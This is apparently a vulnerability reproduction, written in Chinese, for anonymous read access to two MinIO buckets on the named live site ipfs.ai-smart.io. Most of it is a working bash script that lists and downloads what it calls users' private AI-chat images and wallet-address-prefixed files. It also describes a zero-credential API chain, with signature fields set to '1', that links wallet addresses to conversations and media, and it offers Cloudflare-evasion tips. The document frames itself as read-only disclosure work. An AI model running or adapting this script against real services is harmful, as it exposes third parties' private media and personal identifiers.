# ipfs.ai-smart.io 对象存储匿名读取（smart / smart-test 双桶）—— 最小复现

前置：目标可达；**全程只读**；务必 `curl --noproxy '*'` 直连源站（本机代理会造成假阴性）；
无需任何账号、Cookie、Token、签名、Referer。对象 key 可能含空格，URL 中需编码为 `%20`。

## 0) 两个待测桶

| bucket | 观察到的规模 | 特征 |
|---|---|---|
| `smart` | 784 key（697 个 `32hex.(png\|jpg\|jpeg\|webp\|gif)`） | 用户 AI 私聊媒体；`/media/<key>` 与 `/smart/<key>` 同桶别名 |
| `smart-test` | 315 key（一次拉全，IsTruncated=false） | 42 个对象名以用户钱包地址（`0x…`）为前缀；另有 4 个历史探针标记文件 |

> 若 `GET /smart?prefix=smart-test/` 返回空 KeyCount，则 smart-test 不是 smart 的前缀，而是同一 MinIO 实例上的**独立桶**，需单独跑一遍匿名判定。

## 1) 一键脚本（smart 桶；换成 BUCKET 即可测 smart-test）

```bash
#!/usr/bin/env bash
# ipfs.ai-smart.io MinIO 桶匿名 ListBucket + GetObject —— 最小复现
set -u
TARGET="${TARGET:-https://ipfs.ai-smart.io}"
BUCKET="${BUCKET:-smart}"          # 第二个桶: BUCKET=smart-test
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
OUT="${OUT:-./ipfs_${BUCKET}_$$}"; mkdir -p "$OUT"

# ---------- 0) 指纹：S3/MinIO 系（x-amz-* + etag），Cloudflare 前置 ----------
echo "[0] 指纹"
curl -sS --noproxy '*' -A "$UA" -D "$OUT/list.hdr" -o /dev/null \
  "$TARGET/$BUCKET?list-type=2&max-keys=1"
grep -iE '^(HTTP/|server:|x-amz-id-2:|x-amz-request-id:|x-ratelimit-limit:)' "$OUT/list.hdr"

# ---------- 1) ListBucket：匿名列举，全量 key ----------
echo "[1] ListBucket"
curl -sS --noproxy '*' -A "$UA" -D "$OUT/list_hdr.txt" \
  "$TARGET/$BUCKET?list-type=2&max-keys=1000" -o "$OUT/list.xml"
grep -o '<Name>[^<]*' "$OUT/list.xml" | head -1
echo -n "Key 数: "; grep -o '<Key>' "$OUT/list.xml" | wc -l
grep -o '<KeyCount>[^<]*' "$OUT/list.xml" | head -1
grep -o '<IsTruncated>[^<]*' "$OUT/list.xml" | head -1
echo -n "32hex 媒体 key 数: "; grep -oE '<Key>[0-9a-f]{32}\.(png|jpg|jpeg|webp|gif)' "$OUT/list.xml" | wc -l
echo -n "钱包地址前缀 key 数: "; grep -oE '<Key>0x[0-9a-fA-F]{40}' "$OUT/list.xml" | wc -l

# ---------- 2) GetObject：任取一个 key，两个别名对拍（仅 smart 桶有 /media/ 别名） ----------
KEY=$(grep -oE '<Key>[^<]+' "$OUT/list.xml" | sed -n '2p' | sed 's/<Key>//')
KEY_ENC=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1]))' "$KEY")
echo "[2] GetObject key=$KEY"
curl -sS --noproxy '*' -A "$UA" -D "$OUT/obj.hdr" -o "$OUT/obj.bin" "$TARGET/$BUCKET/$KEY_ENC"
grep -iE '^(HTTP/|content-type:|content-length:|etag:|last-modified:)' "$OUT/obj.hdr"
file "$OUT/obj.bin"; sha256sum "$OUT/obj.bin"
if [ "$BUCKET" = "smart" ]; then
  curl -sS --noproxy '*' -A "$UA" -o "$OUT/alias.bin" "$TARGET/media/$KEY_ENC"
  sha256sum "$OUT/alias.bin"   # 与上一行一致 => /media/ 与 /smart/ 同桶根
fi

# ---------- 3) 负向对照：不存在的 key 应 404 NoSuchKey（不是 NoSuchBucket） ----------
echo "[3] 负向对照"
curl -sS --noproxy '*' -A "$UA" -o "$OUT/404.xml" -w 'code=%{http_code}\n' \
  "$TARGET/$BUCKET/doesnotexist-$(date +%s).png"
grep -o '<Code>[^<]*' "$OUT/404.xml"

# ---------- 4) 排除「前缀」误判（对第二桶必做） ----------
echo "[4] 前缀假设检查"
curl -sS --noproxy '*' -A "$UA" "$TARGET/smart?prefix=smart-test/&max-keys=1000" \
  | grep -oE '<KeyCount>[^<]*|<IsTruncated>[^<]*' | head -2

# ---------- 5) 危险扩展直出（内容托管面，smart 桶历史样本） ----------
echo "[5] HTML/SVG 内联直出"
for f in i15029-output encoding validation.html i15029-p_lol.svg; do
  curl -sS --noproxy '*' -A "$UA" -D "$OUT/$f.hdr" -o /dev/null "$TARGET/smart/$f" || true
  echo "--- $f"; grep -iE '^(HTTP/|content-type:|content-disposition:|content-security-policy:)' "$OUT/$f.hdr"
done

echo "done -> $OUT"
```

## 2) 业务侧交叉（可选，把「地址→会话→消息→图片」打通）

同库 forge /collection/mar 零凭证链路条目：

1. `GET /collection/mar/invite/list` → 批量真实钱包地址
2. `GET /collection/mar/conversations/history/<address>` → conversationId（标题常为用户 prompt）
3. `POST /collection/mar/messages/history`（v/r/s/nonce/expire 全填 `"1"`）→ 消息 contents 里的 `/media/<key>`
4. 桶内 key 与消息 URL 文件名一致；对象 Last-Modified 与消息 createdAt 精确差 8 小时（UTC+8）⇒ 同一批用户媒体

## 3) 判据

- ListBucket：`200 application/xml` + `<Name>` 与桶名一致 + 有 `<Key>`；`IsTruncated=false` 表示一次拉全。
- GetObject：`200` + 业务 `content-type`（image/png 等）+ 可被 `file` 识别为真实图片。
- 不存在 key：`404 <Code>NoSuchKey</Code>`；若是 `NoSuchBucket` 说明桶名/路径写错，不是「不可匿名读」。
- 第二桶定性：`/smart?prefix=smart-test/` KeyCount 为空 ⇒ 独立桶。

## 4) 失败常见原因

- 走代理：拿到代理页 / TLS 重置 / 403 —— 必须 `--noproxy '*'`。
- UA 被 Cloudflare 挑战：换正常浏览器 UA，或先访问根域拿 cookie 再重试（匿名判定应以无 cookie 结果为准）。
- 分页：`max-keys` 上限 1000，超过需用 `continuation-token` 续拉，否则漏 key。
- key 含空格/非 ASCII 未编码 → 400；用 `urllib.parse.quote` 处理。
- 桶名大小写、路径别名不同：从业务响应里的媒体 URL 反推桶路径（本目标 `/media/` 即 `smart` 桶根）。

## 5) 边界

- 本次只读：未尝试 PUT/DELETE；smart-test 内 4 个历史探针标记文件**暗示**该实例曾有可用写入通道，但未验证，不能据此定性为已可利用的上传/存储型 output encoding validation。
- 全量对象中未发现配置、DB 口令、keystore、私钥或助记词（五级阴性），不要据此宣称可提现/可上链。
- 对象名中的钱包地址属于第三方 PII：复现时只记录前缀用于证明，不要扩散全量地址与图片。